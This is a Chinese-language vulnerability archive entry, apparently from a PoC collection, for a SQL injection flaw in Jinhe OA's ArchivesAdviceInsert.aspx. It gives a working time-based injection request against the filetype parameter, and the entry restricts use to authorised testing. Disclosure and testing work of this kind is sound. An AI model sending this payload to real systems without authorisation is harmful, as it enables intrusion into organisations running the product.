---
title: 金和OA ArchivesAdviceInsert.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-11-10'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1987708648301924352
biupoc_url: https://poc.biu.life/ti/eRpIdhDALnIzNuv4OT8JkPX8z8kzLC6UcILghZwWA-77WmPxGQAxDYBSKQC-zGwWNrokzqYGQ1BY1W8AXD_OpMkY4y__0g0hDpuE
references:
- https://mrxn.net/jswz/jhsoft-ArchivesAdviceInsert-sqli.html
- https://www.wlaqsys.com/archives/11892
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/8
---

# 金和OA ArchivesAdviceInsert.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eRpIdhDALnIzNuv4OT8JkPX8z8kzLC6UcILghZwWA-77WmPxGQAxDYBSKQC-zGwWNrokzqYGQ1BY1W8AXD_OpMkY4y__0g0hDpuE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-11-10
- **PoC 状态**：Public

## 描述

金和OA ArchivesAdviceInsert.aspx SQL注入漏洞

## PoC

```http
GET /c6/Jhsoft.Web.Archives/ArchivesAdviceInsert.aspx/?fileid=1&filetype=1'waitfor delay'0:0:5'-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_金和oa-archivesadviceinsert-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-archivesadviceinsert-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1987708648301924352
- https://mrxn.net/jswz/jhsoft-ArchivesAdviceInsert-sqli.html
- https://www.wlaqsys.com/archives/11892
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/5
- https://mrxn.net/tag/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/page/8
